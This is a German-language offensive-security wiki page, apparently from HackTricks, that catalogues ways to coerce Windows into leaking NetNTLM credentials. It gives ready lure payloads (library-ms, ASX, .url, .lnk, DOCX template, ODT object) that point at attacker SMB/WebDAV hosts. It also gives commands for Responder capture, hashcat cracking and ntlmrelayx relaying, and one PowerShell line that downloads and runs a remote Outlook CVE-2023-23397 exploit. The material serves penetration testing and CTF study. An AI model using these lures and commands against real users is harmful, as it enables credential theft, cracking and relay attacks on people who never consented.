# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>Orte zum Abgreifen von NTLM-Anmeldedaten

{{#include ../../banners/hacktricks-training.md}}

**Alle großartigen Ideen von [https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/) ansehen – vom Herunterladen einer Microsoft-Word-Datei aus dem Internet bis hin zu NTLM-Lecks: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md und [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>Beschreibbare SMB-Freigabe + durch Explorer ausgelöste UNC-Köder (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

Wenn du **in eine Freigabe schreiben kannst, die Benutzer oder geplante Aufgaben im Explorer durchsuchen**, lege Dateien dort ab, deren Metadaten auf deine UNC-Adresse verweisen (z. B. `\\ATTACKER\share`). Beim Anzeigen des Ordners wird eine **implizite SMB-Authentifizierung** ausgelöst, wodurch ein **NetNTLMv2** -Hash an deinen Listener gesendet wird.<sup>[[1]](#references)</sup>

1. **Köder generieren** (unterstützt SCF/URL/LNK/library-ms/desktop.ini/Office/RTF usw.)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **Auf der beschreibbaren Freigabe ablegen** (in einem beliebigen Ordner, den das Opfer öffnet):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **Mithören und knacken**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows kann mehrere Dateien gleichzeitig abrufen; für alles, was der Explorer in der Vorschau anzeigt (`BROWSE TO FOLDER`), sind keine Klicks erforderlich.

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows-Media-Player-Wiedergabelisten (.ASX/.WAX)

Wenn du ein Ziel dazu bringen kannst, eine von dir kontrollierte Windows-Media-Player-Wiedergabeliste zu öffnen oder in der Vorschau anzuzeigen, kannst du Net‑NTLMv2 abgreifen, indem du den Eintrag auf einen UNC-Pfad verweisen lässt. Der WMP versucht, die referenzierten Medien über SMB abzurufen, und authentifiziert sich dabei implizit.<sup>[[3]](#references)[[4]](#references)</sup>

Beispiel-Payload:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

Ablauf zum Erfassen und Knacken:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>In ZIP-Datei eingebetteter .library-ms-NTLM-Leak (CVE-2025-24071/24055)

Windows Explorer verarbeitet .library-ms-Dateien unsicher, wenn sie direkt aus einem ZIP-Archiv geöffnet werden. Wenn die Bibliotheksdefinition auf einen entfernten UNC-Pfad verweist (z. B. \\attacker\share), führt bereits das Durchsuchen/Starten der .library-ms-Datei im ZIP dazu, dass der Explorer den UNC-Pfad auflistet und NTLM-Authentifizierungsdaten an den Angreifer sendet. Dadurch erhält man einen NetNTLMv2-Hash, der offline geknackt oder möglicherweise weitergeleitet werden kann.<sup>[[2]](#references)</sup>

Minimale .library-ms-Datei mit Verweis auf eine Angreifer-UNC-Adresse

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Vorgehensweise
- Erstelle die .library-ms-Datei mit dem obigen XML (lege deine IP-Adresse/deinen Hostnamen fest).
- Verpacke sie in eine ZIP-Datei (unter Windows: „Senden an“ → „ZIP-komprimierter Ordner“) und übermittle die ZIP-Datei an das Ziel.
- Starte einen NTLM-Erfassungs-Listener und warte, bis das Opfer die .library-ms-Datei aus dem ZIP-Archiv öffnet.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Pfad zur Outlook-Kalendererinnerung (CVE-2023-23397) – Net‑NTLMv2-Leak ohne Klick

Microsoft Outlook für Windows verarbeitete die erweiterte MAPI-Eigenschaft PidLidReminderFileParameter in Kalendereinträgen. Wenn diese Eigenschaft auf einen UNC-Pfad verweist (z. B. \\attacker\share\alert.wav), würde Outlook beim Auslösen der Erinnerung die SMB-Freigabe kontaktieren und Net‑NTLMv2 des Benutzers ohne jeden Klick preisgeben. Dies wurde am 14. März 2023 behoben, ist aber für ältere oder nicht aktualisierte Systeme und die Untersuchung früherer Sicherheitsvorfälle weiterhin sehr relevant.<sup>[[5]](#references)</sup>

Schnelle Ausnutzung mit PowerShell (Outlook-COM):

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

Auf der Listener-Seite:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

Hinweise
- Auf dem Gerät des Opfers muss lediglich Outlook für Windows laufen, wenn die Erinnerung ausgelöst wird.
- Das Leck liefert Net‑NTLMv2, das sich für Offline-Cracking oder Relay-Angriffe eignet (nicht für Pass-the-Hash).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>NTLM-Leck ohne Klick durch .LNK/.URL-Symbole (CVE‑2025‑50154 – Umgehung von CVE‑2025‑24054)

Der Windows-Explorer rendert Verknüpfungssymbole automatisch. Jüngste Untersuchungen haben gezeigt, dass es selbst nach Microsofts Patch vom April 2025 für Verknüpfungen mit UNC-Symbolpfaden noch möglich war, eine NTLM-Authentifizierung ohne Klicks auszulösen, indem das Verknüpfungsziel auf einem UNC-Pfad gehostet und das Symbol lokal gespeichert wurde (die Patch-Umgehung erhielt die Kennung CVE‑2025‑50154). Schon das Anzeigen des Ordners veranlasst den Explorer, Metadaten vom entfernten Ziel abzurufen und dabei NTLM an den SMB-Server des Angreifers zu senden.<sup>[[6]](#references)</sup>

Minimale Internetverknüpfungs-Nutzlast (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

Programmverknüpfungs-Nutzlast (.lnk) mit PowerShell:

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

Ideen zur Verteilung
- Die Verknüpfung in eine ZIP-Datei packen und das Opfer dazu bringen, deren Inhalt anzusehen.
- Die Verknüpfung auf einer beschreibbaren Freigabe ablegen, die das Opfer öffnen wird.
- Weitere Köderdateien im selben Ordner ablegen, damit der Explorer eine Vorschau der Elemente anzeigt.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>NTLM-Leck ohne Klick durch .LNK über den ExtraData-Symbolpfad (CVE‑2026‑25185)

Windows lädt `.lnk`-Metadaten beim **Anzeigen/Vorschau** (Symbolrendering), nicht nur bei der Ausführung. CVE‑2026‑25185 zeigt einen Parsing-Pfad, bei dem **ExtraData** -Blöcke die Shell dazu veranlassen, einen Symbolpfad aufzulösen und **beim Laden** auf das Dateisystem zuzugreifen. Ist der Pfad entfernt, wird dabei NTLM nach außen gesendet.

Wichtige Auslösebedingungen (beobachtet in `CShellLink::_LoadFromStream`):
- **DARWIN_PROPS** (`0xa0000006`) in ExtraData einschließen (Schranke für die Symbolaktualisierungsroutine).
- **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) mit befülltem **TargetUnicode** einschließen.
- Der Loader expandiert Umgebungsvariablen in `TargetUnicode` und ruft für den resultierenden Pfad `PathFileExistsW` auf.

Wird `TargetUnicode` zu einem UNC-Pfad aufgelöst (z. B. `\\attacker\share\icon.ico`), löst bereits das **Anzeigen eines Ordners** , der die Verknüpfung enthält, eine ausgehende Authentifizierung aus. Derselbe Ladepfad kann auch durch **Indizierung** und **Virenschutz-Scans** ausgelöst werden, wodurch eine praktische Angriffsfläche für Lecks ohne Klick entsteht.<sup>[[7]](#references)</sup>

Im Projekt **LnkMeMaybe** stehen Recherchewerkzeuge (Parser/Generator/Benutzeroberfläche) zur Verfügung, um diese Strukturen ohne die Windows-GUI zu erstellen und zu untersuchen.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>WebDAV-Authentifizierungszwang / Anmeldeinformationenvalidierung über `davclnt.dll,DavSetCookie`

Der native **WebDAV-Client** lässt sich missbrauchen, um die aktuelle Anmeldesitzung zur Authentifizierung bei einem beliebigen **HTTP/WebDAV** -Endpunkt zu zwingen:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

Warum das nützlich ist:
- Auf einem **vom Angreifer kontrollierten WebDAV-Server** lässt sich so **NTLM über HTTP** auslösen, ohne einen eigenen Client bereitzustellen.
- Bei **internen Hosts** ist dies eine unauffällige Möglichkeit, zu **überprüfen, wo gestohlene Anmeldeinformationen akzeptiert werden** , bevor man sich lateral weiterbewegt.<sup>[[9]](#references)</sup>
- Der Befehl ist eine gute Alternative, wenn **ausgehender SMB-Verkehr gefiltert wird** , **HTTP/WebDAV** aber weiterhin erreichbar ist.

Hinweise zum Betrieb:
- Der **WebClient** -Dienst muss auf dem Quellhost ausgeführt werden.
- `rundll32.exe` lädt `davclnt.dll`, woraufhin Windows die WebDAV-Authentifizierung mit den **Anmeldeinformationen des aktuellen Benutzers** durchführt.<sup>[[10]](#references)</sup>
- Wenn Sie auf eine von Ihnen kontrollierte Infrastruktur verweisen, verwenden Sie einen NTLM-fähigen HTTP-Listener bzw. ein entsprechendes Relay, zum Beispiel:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

Aus Sicht der Erkennung sind wiederholte Ausführungen von `rundll32.exe davclnt.dll,DavSetCookie` gegen zahlreiche interne Systeme ein starkes Indiz für die **Validierung von Anmeldeinformationen bzw. die Vorbereitung lateraler Bewegungen nach Art eines Password-Sprays** und nicht für normales Benutzerverhalten.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>Remote-Benachrichtigungs-URIs zur Erzwingung von WebDAV-NTLM-Authentifizierung

Wenn eine Anwendung remote konfigurierte Popup- oder Webview-Adressen aufruft, kann eine `file://`-Adresse eine ausgehende Authentifizierung erzwingen, **ohne dass ein Dokument geöffnet oder eine ausführbare Nutzlast gestartet wird**. Im AOMEI-Fall verwies eine Ein-Pixel-Benachrichtigung auf einen entfernten WebDAV-Pfad unter `DavWWWRoot`. Windows versuchte, sich an dieser Adresse mit integrierter Authentifizierung anzumelden, und legte dabei eine NetNTLMv2-Challenge-Response offen. Auslöser war das Aufrufen der URI, nicht die Sichtbarkeit des Popups; es hängt weiterhin vom URI-Handler der Anwendung, dem [Verhalten des Windows WebClient](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), und der Richtlinie für ausgehende Authentifizierung ab.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

Anders als bei der oben beschriebenen befehlsbasierten Erzwingung setzt dieser Einstiegspunkt die Kontrolle über eine [Konfiguration für Softwarebenachrichtigungen](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger) voraus. Das Ein-Pixel-Fenster und die hohe Priorität zeigen, dass eine unauffällige Benachrichtigung den Client dennoch dazu bringen kann, die URI aufzurufen.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>Einfügen einer Office-Vorlage aus der Ferne (.docx/.dotm), um NTLM zu erzwingen

Office-Dokumente können auf eine externe Vorlage verweisen. Wenn Sie die angefügte Vorlage auf einen UNC-Pfad setzen, authentifiziert sich der Benutzer beim Öffnen des Dokuments über SMB.

Minimale Änderungen an DOCX-Beziehungen (innerhalb von word/):

1) Bearbeiten Sie word/settings.xml und fügen Sie den Verweis auf die angefügte Vorlage hinzu:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) Bearbeiten Sie word/_rels/settings.xml.rels und verweisen Sie rId1337 auf Ihren UNC-Pfad:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) Packen Sie die Datei wieder als .docx und stellen Sie sie bereit. Starten Sie Ihren SMB-Capture-Listener und warten Sie, bis die Datei geöffnet wird.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>ODT-externes Objekt für SMB-Authentifizierung

Wenn ein Dokument-Upload-Pfad `.odt` akzeptiert, das Ziel aber keine Office-Dateien im Format `.docx` öffnet, verwenden Sie statt einer Office-Vorlage ein externes OpenDocument-Objekt. Metasploits `auxiliary/fileformat/odt_badodt` erstellt eine ODT-Datei, deren `content.xml` einen Verweis `draw:object` enthält, der beim Laden aufgerufen wird und dem folgenden ähnelt. Legen Sie `LHOST` auf den SMB-Listener fest, laden Sie die ODT-Datei über den zugelassenen Workflow hoch und erfassen Sie die ausgehende NetNTLMv2-Antwort, wenn ein Benutzer oder Dokumentprozessor sie öffnet. Eine Prüfung der Dateinamenerweiterung untersucht diese eingebettete URL nicht; NTLM-Einschränkungen für eingehende Verbindungen auf dem Ziel verhindern nicht zwangsläufig die ausgehende Authentifizierung.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

Ideen für den Umgang mit oder den Missbrauch von NTLM nach der Erfassung finden Sie hier:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Quellen
- [1] [HTB: Breach – Beschreibbare Freigabe als Köder + Responder-Erfassung → NetNTLMv2 knacken → Kerberoast für svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – Authentifizierungsleck durch ZIP-.library‑ms (CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16 bis DA (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — WMP-NTLM-Leck → NTFS-Junction zum Webroot-RCE → FullPowers + GodPotato bis SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 NTLM-Schwachstellen: Ungepatchte Bedrohungen durch Rechteausweitung in Microsoft](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft entschärft Outlook-EoP (CVE‑2023‑23397) und erläutert das NTLM-Leck über PidLidReminderFileParameter](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – Zero-Click, ein NTLM: Umgehung eines Microsoft-Sicherheitspatches (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: Eine Untersuchung von CVE‑2026‑25185](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSec LnkMeMaybe-Tools](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – Wenn der IT-Support anruft: Analyse einer ModeloRAT-Kampagne von Teams bis zur Kompromittierung der Domäne](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.h-Header](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows-Rundll32-WebDAV-Anfrage](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com – Interessante Orte zum Stehlen von NetNTLM-Hashes](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — NTLM-Erfassung durch ODT-externes Objekt](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group und Mandiant – Untersuchung manipulierter, kurzlebiger Lieferketten](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
